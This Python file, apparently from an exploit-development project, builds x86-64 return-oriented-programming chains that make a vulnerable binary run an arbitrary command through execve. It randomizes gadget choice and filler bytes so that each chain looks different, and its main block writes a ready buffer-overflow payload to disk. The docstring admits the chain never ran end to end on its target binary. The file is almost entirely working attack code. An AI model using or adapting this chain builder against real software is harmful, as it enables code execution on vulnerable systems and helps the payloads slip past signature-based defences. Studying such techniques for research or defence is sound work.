"""
M5 / x86-64: build_execve_chain, adapted from src/execve_chain.py.

Same design as the 32-bit version (never push a literal null qword;
produce zero values at runtime via xor; point envp at an already-written
null value rather than needing a dedicated zeroing gadget for it),
ported to the x86-64 syscall convention and the gadget set actually
available on this binary:
  - Syscall args go in rdi (pathname), rsi (argv), rdx (envp), not
    ebx/ecx/edx; the syscall instruction is `syscall`, not `int 0x80`.
  - execve's syscall number is 59 (0x3b), not 11.
  - Every stack-resident value is 8 bytes, not 4.
  - rdi/rsi/rdx all have standalone single-register pop gadgets on this
    binary with no entanglement between them (unlike the 32-bit binary's
    ebx/ecx), so no combined-gadget-finding is needed here.
  - This binary has no `inc reg; ret` gadget at all (x86-64 dropped the
    single-byte INC r32 opcode), so M2's xor+inc trick for building the
    syscall number doesn't transfer. Uses `neg eax; ret` instead (the
    only arithmetic gadget of this shape found, 3 instances): any target
    value in 1..255 can be built by popping its 32-bit two's-complement
    negative (null-byte-free, since that's mostly 0xFF bytes) and
    negating it. `neg eax` only reads/writes the low 32 bits, but the
    full 8-byte value popped onto the stack still has to be null-byte-
    free end to end -- so the unused upper 32 bits are filled with the
    same null-byte-free pattern as the lower half, not left as zero.

M8 stretch goal (2026-11-23): added the same rng/trace polymorphism
extension already applied to src/execve_chain.py (M2) and
src/shellcode_to_rop.py (M4) -- an injected random.Random threaded through
every selection point, randomizing which valid gadget is chosen among
every functionally-equivalent candidate, plus random non-zero filler bytes
in place of the fixed JUNK pattern. Two differences from the 32-bit
version, both consequences of this binary's gadget set (per M5's survey):
  - No combined-gadget concept to randomize across: rdi/rsi/rdx/rax all
    have independent standalone pops, so picking among single-register
    pop candidates is enough -- there's no ebx/ecx-style entanglement
    requiring a "combined gadget covering several registers" fallback.
  - Added a segment-register exclusion (_SEGMENT_REGS) to the pop-gadget
    candidate pool, carried over proactively from the 32-bit polymorphism
    work's Bug 1 (M8, 2026-11-23) rather than waiting to hit it
    empirically. In 64-bit long mode, `pop cs/ss/ds/es` aren't valid
    encodable instructions, so Capstone can't return them as gadgets
    regardless -- but `pop fs`/`pop gs` ARE valid 64-bit instructions
    (via their own two-byte opcodes, 0F A1 / 0F A9) and have exactly the
    same hazard the 32-bit `es` case did: the CPU validates the popped
    value as a segment selector, and an arbitrary junk filler value
    reliably faults. Excluded before selection, same as the 32-bit fix.

Separately discovered while wiring up the N=40 evaluation harness for this
stretch goal, re-confirming M5's own earlier finding rather than
introducing anything new: this binary has zero null-byte-free addresses
anywhere (every address is under 2^32, so the upper 4 bytes of its 8-byte
form are always zero), so build_execve_chain's own null-byte guard on the
write-destination address raises ChainError on the very first write, for
any data_addr, on every seed -- deterministically, independent of which
gadgets get chosen. Gadget-choice randomization cannot route around this.
See src/x64/polymorphism_test.py's own docstring and
claude/project_log.md's 2026-11-23 (M8 stretch) entry for the full
implication: this file's polymorphism is verified for gadget-selection
diversity via trace, not for end-to-end build-and-run success, since the
latter was never achievable against this binary through the plain chain
builder (only M5's stack-pivot technique sidesteps the null-byte problem,
and reworking that to be polymorphic is out of scope here).
"""
import random
import struct
from pwn import ELF
from gadgets import find_gadgets

JUNK = 0x4141414141414141
_SEGMENT_REGS = frozenset({'fs', 'gs'})
_KNOWN_BAD_GADGETS = frozenset()  # none found yet on this binary; kept as a
                                    # placeholder in the same shape as the
                                    # 32-bit file's _KNOWN_BAD_GADGETS, in
                                    # case trace-based analysis ever finds one


class ChainError(Exception):
    pass


def _has_null_byte(n):
    return b'\x00' in struct.pack('<Q', n & 0xffffffffffffffff)


def _rand_nonzero_bytes(rng, n):
    return bytes(rng.randint(1, 255) for _ in range(n))


def _pick_all(gadget_list, **filters):
    return [g for g in gadget_list
            if g['addr'] not in _KNOWN_BAD_GADGETS
            and all(g.get(k) == v for k, v in filters.items())]


def _pick_random(gadget_list, rng, **filters):
    candidates = _pick_all(gadget_list, **filters)
    return rng.choice(candidates) if candidates else None


def _find_pop_seq_candidates(popn, reg, avoid=frozenset()):
    out = []
    for g in popn:
        if g['addr'] in _KNOWN_BAD_GADGETS:
            continue
        if reg not in g['regs']:
            continue
        if any(r in _SEGMENT_REGS for r in g['regs']):
            continue
        if any(r in avoid for r in g['regs'] if r != reg):
            continue
        out.append(g)
    return out


def _find_pop_seq(popn, reg, rng, avoid=frozenset()):
    candidates = _find_pop_seq_candidates(popn, reg, avoid=avoid)
    return rng.choice(candidates) if candidates else None


def _emit_pop_seq(parts, popn_entry, target_reg, value, rng):
    parts.append(struct.pack('<Q', popn_entry['addr']))
    for reg in popn_entry['regs']:
        if reg == target_reg:
            if _has_null_byte(value):
                raise ChainError(f"value 0x{value:016x} being popped contains a null byte")
            parts.append(struct.pack('<Q', value))
        else:
            parts.append(_rand_nonzero_bytes(rng, 8))


def _emit_small_value(parts, gadgets, target_reg, value, rng):
    pop_seq = _find_pop_seq(gadgets['popn'], target_reg, rng)
    neg32_name = {'rax': 'eax', 'rdi': 'edi', 'rsi': 'esi',
                  'rdx': 'edx', 'rbx': 'ebx', 'rcx': 'ecx'}.get(target_reg)
    neg_gadget = _pick_random(gadgets['neg'], rng, reg=neg32_name)
    if not pop_seq or not neg_gadget:
        raise ChainError(f"no way to build a small value in {target_reg} "
                          f"(need a standalone pop and a `neg {neg32_name}` gadget)")

    neg_value_32 = (-value) & 0xffffffff
    full_value = (neg_value_32 << 32) | neg_value_32  # upper half discarded by
                                                        # neg's zero-extension,
                                                        # but still has to pass
                                                        # the null-byte check
    _emit_pop_seq(parts, pop_seq, target_reg, full_value, rng)
    parts.append(struct.pack('<Q', neg_gadget['addr']))


def build_execve_chain(binary_path, command, data_addr, rng=None, trace=None):
    if rng is None:
        rng = random.Random()

    if isinstance(command, str):
        command = command.encode()
    argv_tokens = command.split(b' ')
    if any(len(t) == 0 for t in argv_tokens):
        raise ChainError("command must not have repeated/leading/trailing spaces")

    elf = ELF(binary_path, checksec=False)
    gadgets = find_gadgets(elf)

    write = _pick_random(gadgets['write'], rng, dst='rdx', src='rax')
    pop_rdx = _find_pop_seq(gadgets['popn'], 'rdx', rng)
    pop_rax = _find_pop_seq(gadgets['popn'], 'rax', rng, avoid={'rdx'})
    xor_rax = (_pick_random(gadgets['xor_self'], rng, reg='rax')
               or _pick_random(gadgets['xor_self'], rng, reg='eax'))

    pop_rdi = _find_pop_seq(gadgets['popn'], 'rdi', rng)
    pop_rsi = _find_pop_seq(gadgets['popn'], 'rsi', rng)
    pop_rdx_final = _find_pop_seq(gadgets['popn'], 'rdx', rng)

    syscall_candidates = gadgets['syscall']
    syscall_addr = rng.choice(syscall_candidates) if syscall_candidates else None

    missing = [name for name, g in [
        ('write dst=rdx,src=rax', write), ('pop rdx', pop_rdx), ('pop rax', pop_rax),
        ('xor rax,rax', xor_rax), ('pop rdi', pop_rdi), ('pop rsi', pop_rsi),
        ('syscall', syscall_addr),
    ] if not g]
    if missing:
        raise ChainError(f"missing required gadget(s): {', '.join(missing)}")

    if trace is not None:
        trace.append(('write', write))
        trace.append(('pop_rdx', pop_rdx))
        trace.append(('pop_rax', pop_rax))
        trace.append(('xor_rax', xor_rax))
        trace.append(('pop_rdi', pop_rdi))
        trace.append(('pop_rsi', pop_rsi))
        trace.append(('pop_rdx_final', pop_rdx_final))
        trace.append(('syscall', {'addr': syscall_addr}))

    parts = []

    def emit_write(dest_addr, value_bytes=None, zero=False):
        if _has_null_byte(dest_addr):
            raise ChainError(f"destination address 0x{dest_addr:016x} contains a null byte")
        _emit_pop_seq(parts, pop_rdx, 'rdx', dest_addr, rng)
        if zero:
            parts.append(struct.pack('<Q', xor_rax['addr']))
        else:
            value = struct.unpack('<Q', value_bytes)[0]
            if _has_null_byte(value):
                raise ChainError(f"value 0x{value:016x} being written contains a null byte")
            _emit_pop_seq(parts, pop_rax, 'rax', value, rng)
        parts.append(struct.pack('<Q', write['addr']))

    addr = data_addr
    token_addrs = []
    for tok in argv_tokens:
        token_addrs.append(addr)
        i = 0
        while i < len(tok):
            chunk = tok[i:i + 8]
            if len(chunk) < 8:
                chunk = chunk + _rand_nonzero_bytes(rng, 8 - len(chunk))
            emit_write(addr, chunk)
            addr += 8
            i += 8
        term_addr = token_addrs[-1] + len(tok)
        emit_write(term_addr, zero=True)
        addr = term_addr + 8

    argv_array_addr = addr
    for ta in token_addrs:
        emit_write(addr, struct.pack('<Q', ta))
        addr += 8
    envp_zero_addr = addr
    emit_write(addr, zero=True)
    addr += 8

    _emit_pop_seq(parts, pop_rdi, 'rdi', token_addrs[0], rng)
    _emit_pop_seq(parts, pop_rsi, 'rsi', argv_array_addr, rng)
    _emit_pop_seq(parts, pop_rdx_final, 'rdx', envp_zero_addr, rng)
    _emit_small_value(parts, gadgets, 'rax', 59, rng)
    parts.append(struct.pack('<Q', syscall_addr))

    return b''.join(parts)


if __name__ == '__main__':
    import sys
    from offset_finder import find_offset

    binary, command, data_addr_hex = sys.argv[1], sys.argv[2], sys.argv[3]
    data_addr = int(data_addr_hex, 16)
    seed = int(sys.argv[4]) if len(sys.argv) > 4 else None
    rng = random.Random(seed) if seed is not None else None

    offset = find_offset(binary)
    chain = build_execve_chain(binary, command, data_addr, rng=rng)
    payload = b'A' * offset + chain

    with open('exploit_payload', 'wb') as f:
        f.write(payload)

    print(f"offset={offset}, chain={len(chain)} bytes, written to ./exploit_payload")
